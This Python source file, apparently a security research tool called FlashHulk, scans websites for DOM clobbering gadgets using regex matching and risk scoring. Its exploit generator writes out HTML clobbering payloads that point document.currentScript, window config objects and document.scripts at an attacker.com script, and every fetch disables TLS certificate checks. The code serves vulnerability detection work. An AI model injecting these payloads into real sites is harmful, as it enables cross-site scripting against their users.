#!/usr/bin/env python3
"""
FlashHulk v2.0 - Improved DOM Clobbering Fast Scanner

Improvements over v1:
1. Better error handling for invalid URLs and network issues
2. URL normalization and validation
3. Reduced false positives through smarter pattern matching
4. Integration ready for TheHulk deep analysis
5. Better risk scoring based on TheHulk's confirmed patterns

Usage:
    python tiered_scanner_v2.py --urls urls.txt --output results.json
    python tiered_scanner_v2.py --url https://example.com --deep
"""

import json
import argparse
import sys
import os
import time
import re
from typing import List, Dict, Optional, Tuple
from dataclasses import dataclass, asdict, field
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from urllib.parse import urlparse, urljoin
import urllib.request
import urllib.error
import ssl
import socket

def load_urls_from_file(filepath: str) -> List[str]:
    """Load URLs from file with proper encoding handling"""
    urls = []
    
    # Try different encodings
    encodings = ['utf-8-sig', 'utf-8', 'utf-16', 'latin-1']
    
    content = None
    for enc in encodings:
        try:
            with open(filepath, 'r', encoding=enc) as f:
                content = f.read()
            break
        except UnicodeDecodeError:
            continue
    
    if content is None:
        with open(filepath, 'rb') as f:
            raw = f.read()
        if raw.startswith(b'\xff\xfe'):
            content = raw[2:].decode('utf-16-le', errors='ignore')
        elif raw.startswith(b'\xef\xbb\xbf'):
            content = raw[3:].decode('utf-8', errors='ignore')
        else:
            content = raw.decode('utf-8', errors='ignore')
    
    for line in content.splitlines():
        line = line.strip()
        line = line.lstrip('\ufeff\ufffe')
        if line.startswith('ÿþ'):
            line = line[2:]
        line = line.strip()
        
        if line and not line.startswith('#'):
            urls.append(line)
    
    return urls

@dataclass
class ScanResult:
    """Result of a tiered scan"""
    url: str
    normalized_url: str
    scan_level: str  # "fast" or "deep"
    timestamp: str
    duration_seconds: float
    risk_score: int
    risk_level: str  # "CRITICAL", "HIGH", "MEDIUM", "LOW", "NONE"
    recommendation: str
    findings_count: int
    confirmed_patterns: int  # Patterns that match TheHulk's confirmed gadgets
    findings: List[Dict] = field(default_factory=list)
    exploits: List[Dict] = field(default_factory=list)
    deep_scan_needed: bool = False
    deep_scan_result: Optional[Dict] = None
    error: Optional[str] = None
    error_type: Optional[str] = None  # "NETWORK", "PARSE", "TIMEOUT", "INVALID_URL"


class URLValidator:
    """Validates and normalizes URLs"""
    
    @staticmethod
    def normalize(url: str) -> Tuple[str, Optional[str]]:
        """Normalize URL and return (normalized_url, error_or_none)"""
        if not url:
            return "", "Empty URL"
        
        # Clean the URL
        url = url.strip()
        
        # Remove BOM characters (UTF-8 and UTF-16)
        url = url.lstrip('\ufeff\ufffe\xef\xbb\xbf')
        if url.startswith('ÿþ'):
            url = url[2:]
        
        url = url.strip()
        
        if not url:
            return "", "Empty URL after cleanup"
        
        # Add scheme if missing
        if not url.startswith(('http://', 'https://')):
            url = 'https://' + url
        
        try:
            from urllib.parse import urlparse
            parsed = urlparse(url)
            
            domain = parsed.netloc
            
            if not domain:
                return url, f"No domain found"
            
            # Remove port if present
            if ':' in domain:
                domain = domain.split(':')[0]
            
            domain = domain.lower()
            if domain in ('localhost', '127.0.0.1'):
                return url, None
            # Simple validation: must have at least one dot
            if '.' not in domain:
                return url, f"Invalid domain (no TLD): {domain}"
            
            # Just check it's not empty and has reasonable characters
            # Allow: a-z, 0-9, dots, hyphens
            if not domain:
                return url, "Empty domain"
            
            # Very permissive check - just ensure no weird characters
            allowed = set('abcdefghijklmnopqrstuvwxyz0123456789.-')
            if not all(c in allowed for c in domain):
                return url, f"Invalid characters in domain: {domain}"
            
            # Make sure it doesn't start/end with dot or hyphen
            if domain.startswith('.') or domain.startswith('-'):
                return url, f"Domain cannot start with . or -: {domain}"
            if domain.endswith('.') or domain.endswith('-'):
                return url, f"Domain cannot end with . or -: {domain}"
            
            return url, None
            
        except Exception as e:
            return url, f"URL parse error: {str(e)}"
    
    @staticmethod
    def is_accessible(url: str, timeout: int = 10) -> Tuple[bool, Optional[str]]:
        """Check if URL is accessible (HEAD request)"""
        # Skip this check - let the actual fetch handle errors
        return True, None
    
    @staticmethod
    def is_accessible(url: str, timeout: int = 10) -> Tuple[bool, Optional[str]]:
        """Check if URL is accessible"""
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            
            req = urllib.request.Request(url, headers={
                'User-Agent': 'Mozilla/5.0 (compatible; FlashHulk/2.0)'
            })
            
            with urllib.request.urlopen(req, timeout=timeout, context=ctx) as response:
                return True, None
                
        except urllib.error.HTTPError as e:
            return False, f"HTTP {e.code}: {e.reason}"
        except urllib.error.URLError as e:
            return False, f"URL Error: {str(e.reason)}"
        except socket.timeout:
            return False, "Connection timeout"
        except Exception as e:
            return False, str(e)


class ConfirmedPatterns:
    """
    Patterns confirmed by TheHulk's taint analysis.
    These have verified source->sink flows in real-world libraries.
    """
    
    # From TheHulk's detected flows on notebooks.gesis.org
    CONFIRMED_GADGETS = {
        # document.currentScript -> script.src (Webpack, Vite, etc.)
        "currentScript_to_scriptSrc": {
            "source": r"document\.currentScript(?:\.src)?",
            "sink": r"(?:\.src\s*=|script\.src)",
            "weight": 50,  # High weight - confirmed exploitable
            "cves": ["CVE-2024-43788", "CVE-2024-45812"],
            "libraries": ["webpack", "vite", "parcel"]
        },
        
        # window.X -> script.src (configuration objects)
        "windowConfig_to_scriptSrc": {
            "source": r"window\.(\w+)(?:\.(?:config|url|src|host|base|root|path))?",
            "sink": r"\.src\s*=",
            "requires_lookup": True,  # Needs property chain
            "weight": 40,
            "cves": [],
            "libraries": ["etracker", "analytics"]
        },
        
        # document.scripts -> eval/Function (Google API)
        "scripts_to_eval": {
            "source": r"document\.scripts",
            "sink": r"(?:eval|Function)\s*\(",
            "weight": 45,
            "cves": [],
            "libraries": ["google-api-client"]
        },
        
        # MathJax pattern: window.MathJax undefined check
        "mathjax_pattern": {
            "source": r"(?:!|typeof\s+)window\.MathJax",
            "sink": r"\.(?:src|href)\s*=",
            "weight": 35,
            "cves": [],
            "libraries": ["mathjax"]
        },
        
        # forms collection -> action/submit
        "forms_to_action": {
            "source": r"document\.forms(?:\[|\.)",
            "sink": r"(?:\.action\s*=|\.submit\s*\()",
            "weight": 30,
            "cves": [],
            "libraries": []
        }
    }
    
    # High-risk but unconfirmed patterns (need verification)
    SUSPICIOUS_PATTERNS = {
        "getElementById_innerHTML": {
            "source": r"getElementById\s*\(['\"][^'\"]+['\"]\s*\)",
            "sink": r"\.innerHTML\s*=",
            "weight": 15,
        },
        "getElementsByName_value": {
            "source": r"getElementsByName\s*\(['\"][^'\"]+['\"]\s*\)",
            "sink": r"(?:\.value|\.src|\.href)",
            "weight": 10,
        }
    }
    
    # Patterns that often produce false positives
    FALSE_POSITIVE_INDICATORS = [
        # Hardcoded safe values
        r"\.src\s*=\s*['\"]https?://[^'\"]+['\"]",  # Hardcoded URL
        r"\.src\s*=\s*['\"]data:",  # Data URL
        r"\.src\s*=\s*['\"]blob:",  # Blob URL
        
        # Validation/sanitization
        r"(?:sanitize|escape|encode|validate)\s*\(",
        r"DOMPurify",
        r"trusted[Tt]ypes",
        
        # Common safe patterns
        r"createElement\s*\(\s*['\"]script['\"]\s*\)",  # Creating new script
    ]


class ImprovedFastScanner:
    """
    Improved fast scanner with reduced false positives.
    """
    
    def __init__(self, verbose: bool = False, timeout: int = 30):
        self.verbose = verbose
        self.timeout = timeout
        self.confirmed = ConfirmedPatterns()
        
    def scan_url(self, url: str) -> Dict:
        """Scan a URL with improved error handling"""
        results = {
            "url": url,
            "normalized_url": url,
            "findings": [],
            "confirmed_findings": [],
            "risk_score": 0,
            "scripts_analyzed": 0,
            "error": None,
            "error_type": None
        }
        
        # Validate and normalize URL
        normalized_url, error = URLValidator.normalize(url)
        results["normalized_url"] = normalized_url
        
        if error:
            results["error"] = error
            results["error_type"] = "INVALID_URL"
            return results
        
        # Check accessibility
        accessible, access_error = URLValidator.is_accessible(normalized_url, self.timeout)
        if not accessible:
            results["error"] = access_error
            results["error_type"] = "NETWORK"
            return results
        
        try:
            # Fetch the page
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            
            req = urllib.request.Request(normalized_url, headers={
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            })
            
            with urllib.request.urlopen(req, timeout=self.timeout, context=ctx) as response:
                content_type = response.headers.get('Content-Type', '')
                if 'text/html' not in content_type and 'application/xhtml' not in content_type:
                    # Not HTML, might be JSON API or other
                    results["error"] = f"Not HTML content: {content_type}"
                    results["error_type"] = "PARSE"
                    return results
                    
                html = response.read().decode('utf-8', errors='ignore')
            
            # Extract and analyze JavaScript
            self._analyze_page(html, normalized_url, results)
            
        except urllib.error.HTTPError as e:
            results["error"] = f"HTTP {e.code}: {e.reason}"
            results["error_type"] = "NETWORK"
        except urllib.error.URLError as e:
            results["error"] = f"URL Error: {str(e.reason)}"
            results["error_type"] = "NETWORK"
        except socket.timeout:
            results["error"] = "Request timeout"
            results["error_type"] = "TIMEOUT"
        except Exception as e:
            results["error"] = str(e)
            results["error_type"] = "PARSE"
        
        # Calculate final risk score
        self._calculate_risk_score(results)
        
        return results
    
    def _analyze_page(self, html: str, base_url: str, results: Dict):
        """Analyze HTML page for DOM clobbering patterns"""
        from html.parser import HTMLParser
        
        class ScriptExtractor(HTMLParser):
            def __init__(self):
                super().__init__()
                self.scripts = []
                self.inline_scripts = []
                self.in_script = False
                self.current_script = ""
                
            def handle_starttag(self, tag, attrs):
                if tag == 'script':
                    self.in_script = True
                    attrs_dict = dict(attrs)
                    src = attrs_dict.get('src')
                    if src:
                        self.scripts.append(src)
                    self.current_script = ""
                    
            def handle_endtag(self, tag):
                if tag == 'script' and self.in_script:
                    if self.current_script.strip():
                        self.inline_scripts.append(self.current_script)
                    self.in_script = False
                    
            def handle_data(self, data):
                if self.in_script:
                    self.current_script += data
        
        try:
            extractor = ScriptExtractor()
            extractor.feed(html)
        except Exception as e:
            if self.verbose:
                print(f"  [!] HTML parse error: {e}", file=sys.stderr)
            return
        
        # Analyze inline scripts
        for i, script in enumerate(extractor.inline_scripts):
            findings = self._analyze_javascript(script, f"{base_url}#inline-{i}")
            results["findings"].extend(findings["all"])
            results["confirmed_findings"].extend(findings["confirmed"])
            results["scripts_analyzed"] += 1
        
        # Analyze external scripts (limit to important ones)
        for script_url in extractor.scripts[:10]:
            full_url = self._resolve_url(script_url, base_url)
            if not full_url:
                continue
                
            try:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                
                req = urllib.request.Request(full_url, headers={
                    'User-Agent': 'Mozilla/5.0 (compatible; FlashHulk/2.0)'
                })
                
                with urllib.request.urlopen(req, timeout=10, context=ctx) as response:
                    js_code = response.read().decode('utf-8', errors='ignore')
                    
                findings = self._analyze_javascript(js_code, full_url)
                results["findings"].extend(findings["all"])
                results["confirmed_findings"].extend(findings["confirmed"])
                results["scripts_analyzed"] += 1
                
            except Exception as e:
                if self.verbose:
                    print(f"  [!] Failed to fetch {full_url}: {e}", file=sys.stderr)
    
    def _resolve_url(self, script_url: str, base_url: str) -> Optional[str]:
        """Resolve script URL to absolute URL"""
        if script_url.startswith(('http://', 'https://')):
            return script_url
        elif script_url.startswith('//'):
            return 'https:' + script_url
        elif script_url.startswith('/'):
            parsed = urlparse(base_url)
            return f"{parsed.scheme}://{parsed.netloc}{script_url}"
        else:
            return urljoin(base_url, script_url)
    
    def _analyze_javascript(self, js_code: str, source: str) -> Dict:
        """Analyze JavaScript for DOM clobbering patterns"""
        findings = {"all": [], "confirmed": []}
        seen_patterns = set()  # NEW: Track unique patterns per file
        
        # Check for false positive indicators first
        has_sanitization = any(
            re.search(pattern, js_code, re.IGNORECASE)
            for pattern in self.confirmed.FALSE_POSITIVE_INDICATORS
        )
        
        # Check confirmed gadget patterns
        for gadget_name, gadget in self.confirmed.CONFIRMED_GADGETS.items():
            # NEW: Skip if we already found this gadget in this file
            if gadget_name in seen_patterns:
                continue
                
            source_matches = list(re.finditer(gadget["source"], js_code, re.IGNORECASE))
            sink_matches = list(re.finditer(gadget["sink"], js_code, re.IGNORECASE))
            
            if source_matches and sink_matches:
                found_valid = False  # NEW: Track if we found a valid match
                
                for src_match in source_matches:
                    if found_valid:  # NEW: Break outer loop too
                        break
                        
                    src_line = js_code[:src_match.start()].count('\n')
                    
                    for sink_match in sink_matches:
                        sink_line = js_code[:sink_match.start()].count('\n')
                        
                        if abs(src_line - sink_line) <= 100:
                            # Check if this looks like a false positive
                            context = js_code[max(0, sink_match.start()-50):sink_match.end()+50]
                            is_hardcoded = re.search(r"=\s*['\"]https?://", context)
                            
                            if is_hardcoded and has_sanitization:
                                continue  # Skip false positive
                            
                            finding = {
                                "pattern": gadget_name,
                                "source": src_match.group(0),
                                "sink": sink_match.group(0),
                                "source_line": src_line + 1,
                                "sink_line": sink_line + 1,
                                "weight": gadget["weight"],
                                "is_confirmed": True,
                                "cves": gadget.get("cves", []),
                                "libraries": gadget.get("libraries", []),
                                "file": source
                            }
                            findings["all"].append(finding)
                            findings["confirmed"].append(finding)
                            seen_patterns.add(gadget_name)  # NEW: Mark as seen
                            found_valid = True  # NEW: Signal to break outer loop
                            break
        
        # Check suspicious patterns (lower weight) - same fix applied
        for pattern_name, pattern in self.confirmed.SUSPICIOUS_PATTERNS.items():
            if pattern_name in seen_patterns:
                continue
                
            source_matches = list(re.finditer(pattern["source"], js_code, re.IGNORECASE))
            sink_matches = list(re.finditer(pattern["sink"], js_code, re.IGNORECASE))
            
            if source_matches and sink_matches:
                found_valid = False
                
                for src_match in source_matches:
                    if found_valid:
                        break
                        
                    src_line = js_code[:src_match.start()].count('\n')
                    
                    for sink_match in sink_matches:
                        sink_line = js_code[:sink_match.start()].count('\n')
                        
                        if abs(src_line - sink_line) <= 50:
                            finding = {
                                "pattern": pattern_name,
                                "source": src_match.group(0),
                                "sink": sink_match.group(0),
                                "source_line": src_line + 1,
                                "sink_line": sink_line + 1,
                                "weight": pattern["weight"],
                                "is_confirmed": False,
                                "file": source
                            }
                            findings["all"].append(finding)
                            seen_patterns.add(pattern_name)
                            found_valid = True
                            break
        
        return findings
    
    def _calculate_risk_score(self, results: Dict):
        """Calculate risk score with tiered scoring to prevent inflation"""
        
        # Count unique patterns across all files
        unique_confirmed = set()
        unique_suspicious = set()
        
        for finding in results.get("confirmed_findings", []):
            unique_confirmed.add(finding.get("pattern"))
        
        for finding in results.get("findings", []):
            if not finding.get("is_confirmed"):
                unique_suspicious.add(finding.get("pattern"))
        
        confirmed_count = len(unique_confirmed)
        suspicious_count = len(unique_suspicious)
        
        # Tiered scoring for confirmed patterns (max 200)
        if confirmed_count == 0:
            confirmed_score = 0
        elif confirmed_count == 1:
            confirmed_score = 40
        elif confirmed_count == 2:
            confirmed_score = 70
        elif confirmed_count <= 4:
            confirmed_score = 100
        elif confirmed_count <= 7:
            confirmed_score = 150
        else:
            confirmed_score = 200  # Cap at 200
        
        # Tiered scoring for suspicious patterns (max 50)
        if suspicious_count == 0:
            suspicious_score = 0
        elif suspicious_count <= 2:
            suspicious_score = 10
        elif suspicious_count <= 5:
            suspicious_score = 25
        else:
            suspicious_score = 50  # Cap at 50
        
        results["risk_score"] = confirmed_score + suspicious_score
        results["unique_confirmed_patterns"] = confirmed_count
        results["unique_suspicious_patterns"] = suspicious_count
        
        # Set risk level based on new scoring
        score = results["risk_score"]
        if score >= 150:
            results["risk_level"] = "CRITICAL"
            results["recommendation"] = "DEEP_ANALYSIS_REQUIRED"
        elif score >= 70:
            results["risk_level"] = "HIGH"
            results["recommendation"] = "DEEP_ANALYSIS_RECOMMENDED"
        elif score >= 30:
            results["risk_level"] = "MEDIUM"
            results["recommendation"] = "MANUAL_REVIEW"
        elif score > 0:
            results["risk_level"] = "LOW"
            results["recommendation"] = "LOW_PRIORITY"
        else:
            results["risk_level"] = "NONE"
            results["recommendation"] = "LIKELY_SAFE"


class TieredScannerV2:
  
    
    DEEP_SCAN_THRESHOLD = 30   # Confirmed patterns usually score 30+
    CRITICAL_THRESHOLD = 100    # Multiple confirmed patterns
    
    def __init__(self, 
                 verbose: bool = False,
                 workers: int = 4,
                 timeout: int = 30,
                 hulk_path: Optional[str] = None):
        self.verbose = verbose
        self.workers = workers
        self.timeout = timeout
        self.hulk_path = hulk_path or self._find_hulk_path()
        self.fast_scanner = ImprovedFastScanner(verbose=verbose, timeout=timeout)
        
    def _find_hulk_path(self) -> Optional[str]:
        """Try to find TheHulk installation"""
        possible_paths = [
            "/mnt/c/Users/Owner/Desktop/TheHulk",
            os.path.expanduser("~/TheHulk"),
            "./TheHulk",
            "../TheHulk",
        ]
        for path in possible_paths:
            if os.path.exists(path):
                return path
        return None
    
    def scan_url(self, url: str, force_deep: bool = False) -> ScanResult:
        """Scan a single URL"""
        start_time = time.time()
        
        result = self.fast_scanner.scan_url(url)
        duration = time.time() - start_time
        
        scan_result = ScanResult(
            url=url,
            normalized_url=result.get("normalized_url", url),
            scan_level="fast",
            timestamp=datetime.now().isoformat(),
            duration_seconds=round(duration, 2),
            risk_score=result.get("risk_score", 0),
            risk_level=result.get("risk_level", "NONE"),
            recommendation=result.get("recommendation", "UNKNOWN"),
            findings_count=len(result.get("findings", [])),
            confirmed_patterns=len(result.get("confirmed_findings", [])),
            findings=result.get("findings", []),
            exploits=[],  # Generate exploits for confirmed patterns
            deep_scan_needed=result.get("risk_score", 0) >= self.DEEP_SCAN_THRESHOLD,
            error=result.get("error"),
            error_type=result.get("error_type")
        )
        
        # Generate exploits for confirmed findings
        if scan_result.confirmed_patterns > 0:
            scan_result.exploits = self._generate_exploits(result.get("confirmed_findings", []))
        
        # Deep scan if needed
        if force_deep or scan_result.deep_scan_needed:
            if self.verbose and not scan_result.error:
                print(f"  [*] Running deep analysis for {url}", file=sys.stderr)
            scan_result.deep_scan_result = self.deep_scan(url)
            scan_result.scan_level = "deep"
        
        return scan_result
    
    def _generate_exploits(self, findings: List[Dict]) -> List[Dict]:
        """Generate exploit payloads for findings"""
        exploits = []
        seen = set()
        
        for finding in findings:
            pattern = finding.get("pattern", "")
            
            if "currentScript" in pattern:
                html = '<img name="currentScript" src="https://attacker.com/evil.js" />'
                if html not in seen:
                    exploits.append({
                        "html": html,
                        "type": "XSS",
                        "description": "Clobber document.currentScript",
                        "confidence": 0.95
                    })
                    seen.add(html)
                    
            elif "windowConfig" in pattern:
                # Extract config name from source
                source = finding.get("source", "")
                match = re.search(r"window\.(\w+)", source)
                prop = match.group(1) if match else "config"
                
                html = f'<a id="{prop}"></a><a id="{prop}" name="url" href="https://attacker.com/evil.js"></a>'
                if html not in seen:
                    exploits.append({
                        "html": html,
                        "type": "XSS",
                        "description": f"Clobber window.{prop}",
                        "confidence": 0.85
                    })
                    seen.add(html)
                    
            elif "scripts" in pattern:
                html = '<iframe name="scripts" src="https://attacker.com/evil.js"></iframe>'
                if html not in seen:
                    exploits.append({
                        "html": html,
                        "type": "XSS",
                        "description": "Clobber document.scripts collection",
                        "confidence": 0.90
                    })
                    seen.add(html)
        
        return exploits[:10]  # Limit to top 10
    
    def deep_scan(self, url: str) -> Optional[Dict]:
        """Perform deep analysis using TheHulk"""
        if not self.hulk_path:
            return {"status": "skipped", "reason": "TheHulk not found"}
        
        # TODO: Integrate with TheHulk's actual analysis
        # This would involve:
        # 1. Adding URL to TheHulk's URL list
        # 2. Running the crawler with taint analysis
        # 3. Parsing the taintflows.json output
        
        return {
            "status": "integration_pending",
            "hulk_path": self.hulk_path,
            "message": "Use TheHulk directly for confirmed deep analysis"
        }
    
    def scan_batch(self, urls: List[str], force_deep: bool = False) -> List[ScanResult]:
        """Scan multiple URLs in parallel"""
        results = []
        total = len(urls)
        
        with ThreadPoolExecutor(max_workers=self.workers) as executor:
            future_to_url = {
                executor.submit(self.scan_url, url, force_deep): url
                for url in urls
            }
            
            for i, future in enumerate(as_completed(future_to_url), 1):
                url = future_to_url[future]
                try:
                    result = future.result()
                    results.append(result)
                    
                    if self.verbose:
                        if result.error:
                            print(f"  [{i}/{total}] ✗ {url}: {result.error}", file=sys.stderr)
                        elif result.deep_scan_needed:
                            print(f"  [{i}/{total}] ⚠️ {url} (score: {result.risk_score}, "
                                  f"confirmed: {result.confirmed_patterns})", file=sys.stderr)
                        else:
                            print(f"  [{i}/{total}] ✓ {url} (score: {result.risk_score})", 
                                  file=sys.stderr)
                            
                except Exception as e:
                    if self.verbose:
                        print(f"  [{i}/{total}] ✗ {url}: {e}", file=sys.stderr)
        
        results.sort(key=lambda r: r.risk_score, reverse=True)
        return results
    
    def generate_summary(self, results: List[ScanResult]) -> Dict:
        """Generate summary of scan results"""
        total = len(results)
        errors = [r for r in results if r.error]
        high_risk = [r for r in results if r.risk_score >= self.DEEP_SCAN_THRESHOLD]
        critical = [r for r in results if r.risk_score >= self.CRITICAL_THRESHOLD]
        
        total_time = sum(r.duration_seconds for r in results)
        
        return {
            "total_scanned": total,
            "successful_scans": total - len(errors),
            "error_count": len(errors),
            "high_risk_count": len(high_risk),
            "critical_count": len(critical),
            "total_findings": sum(r.findings_count for r in results),
            "total_confirmed_patterns": sum(r.confirmed_patterns for r in results),
            "total_exploits": sum(len(r.exploits) for r in results),
            "total_scan_time": round(total_time, 2),
            "average_scan_time": round(total_time / total, 2) if total else 0,
            "high_risk_urls": [r.url for r in high_risk],
            "critical_urls": [r.url for r in critical],
            "errors": [{"url": r.url, "error": r.error, "type": r.error_type} for r in errors],
            "recommendation": self._overall_recommendation(results)
        }
    
    def _overall_recommendation(self, results: List[ScanResult]) -> str:
        """Generate overall recommendation"""
        critical = [r for r in results if r.risk_score >= self.CRITICAL_THRESHOLD]
        high_risk = [r for r in results if r.risk_score >= self.DEEP_SCAN_THRESHOLD]
        confirmed = sum(r.confirmed_patterns for r in results)
        
        if critical:
            return (f"CRITICAL: {len(critical)} URLs have confirmed DOM clobbering patterns. "
                    f"({confirmed} total confirmed gadgets). Run TheHulk for exploit verification.")
        elif high_risk:
            return (f"HIGH: {len(high_risk)} URLs show suspicious patterns. "
                    f"Deep analysis recommended.")
        else:
            return "LOW: No significant DOM clobbering patterns detected."


def main():
    parser = argparse.ArgumentParser(
        description="FlashHulk v2.0 - Improved DOM Clobbering Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Scan single URL
  python tiered_scanner_v2.py --url https://example.com
  
  # Batch scan with verbose output
  python tiered_scanner_v2.py --urls urls.txt -v --output results.json
  
  # Force deep analysis
  python tiered_scanner_v2.py --url https://example.com --deep
        """
    )
    
    parser.add_argument('--url', help='Single URL to scan')
    parser.add_argument('--urls', help='File with URLs (one per line)')
    parser.add_argument('--output', '-o', help='Output JSON file')
    parser.add_argument('--deep', action='store_true', help='Force deep analysis')
    parser.add_argument('--workers', type=int, default=4, help='Parallel workers')
    parser.add_argument('--timeout', type=int, default=30, help='Request timeout')
    parser.add_argument('--verbose', '-v', action='store_true', help='Verbose output')
    
    args = parser.parse_args()
    
    if not args.url and not args.urls:
        parser.print_help()
        sys.exit(1)
    
    scanner = TieredScannerV2(
        verbose=args.verbose,
        workers=args.workers,
        timeout=args.timeout
    )
    
    if args.url:
        print(f"Scanning: {args.url}", file=sys.stderr)
        result = scanner.scan_url(args.url, force_deep=args.deep)
        
        if args.output:
            with open(args.output, 'w') as f:
                json.dump(asdict(result), f, indent=2)
        else:
            print(json.dumps(asdict(result), indent=2))
    else:
        with open(args.urls, 'r') as f:
            urls = load_urls_from_file(args.urls)
        
        print(f"Scanning {len(urls)} URLs with {args.workers} workers...", file=sys.stderr)
        start_time = time.time()
        
        results = scanner.scan_batch(urls, force_deep=args.deep)
        summary = scanner.generate_summary(results)
        
        print(f"\nCompleted in {time.time() - start_time:.1f}s", file=sys.stderr)
        
        output = {
            "summary": summary,
            "results": [asdict(r) for r in results]
        }
        
        if args.output:
            with open(args.output, 'w') as f:
                json.dump(output, f, indent=2)
            print(f"Results saved to {args.output}", file=sys.stderr)
        else:
            print(json.dumps(output, indent=2))
        
        # Print summary
        print(f"\n{'='*60}", file=sys.stderr)
        print("SCAN SUMMARY (v2.0 - Improved)", file=sys.stderr)
        print('='*60, file=sys.stderr)
        print(f"Total scanned: {summary['total_scanned']}", file=sys.stderr)
        print(f"Successful: {summary['successful_scans']}", file=sys.stderr)
        print(f"Errors: {summary['error_count']}", file=sys.stderr)
        print(f"High-risk: {summary['high_risk_count']}", file=sys.stderr)
        print(f"Critical: {summary['critical_count']}", file=sys.stderr)
        print(f"Confirmed patterns: {summary['total_confirmed_patterns']}", file=sys.stderr)
        print(f"Exploits generated: {summary['total_exploits']}", file=sys.stderr)
        print(f"\nRecommendation: {summary['recommendation']}", file=sys.stderr)
        
        if summary['critical_urls']:
            print(f"\nCritical URLs:", file=sys.stderr)
            for url in summary['critical_urls'][:10]:
                print(f"  - {url}", file=sys.stderr)
        
        if summary['errors']:
            print(f"\nFailed URLs:", file=sys.stderr)
            for err in summary['errors'][:5]:
                print(f"  - {err['url']}: {err['error']}", file=sys.stderr)


if __name__ == "__main__":
    main()
